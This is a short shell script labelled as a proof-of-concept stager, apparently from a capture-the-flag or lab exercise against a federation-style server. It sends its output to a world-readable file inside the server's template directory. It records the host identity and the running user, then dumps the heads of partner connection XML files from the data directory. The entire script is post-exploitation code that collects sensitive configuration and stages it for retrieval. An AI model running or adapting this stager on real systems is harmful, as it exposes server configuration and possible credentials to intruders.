#!/bin/sh
OUT=/opt/out/instance/server/default/conf/template/clf1797760381.out
exec > "$OUT" 2>&1
chmod 644 "$OUT" 2>/dev/null || true
echo "[poc] stager run $(date -u +%FT%TZ) on $(hostname 2>/dev/null)"
echo "[poc] id=$(id 2>/dev/null)"
echo "[poc] ---------------- user script ----------------"
echo "=== challenge-added partner connection XMLs ==="
for f in /opt/out/instance/server/default/data/connections/0/4c9cf57b*.xml \
         /opt/out/instance/server/default/data/connections/0/2325321bb*.xml; do
  echo "--- $f ($(stat -c%s $f) B) ---"
  head -5 $f
done

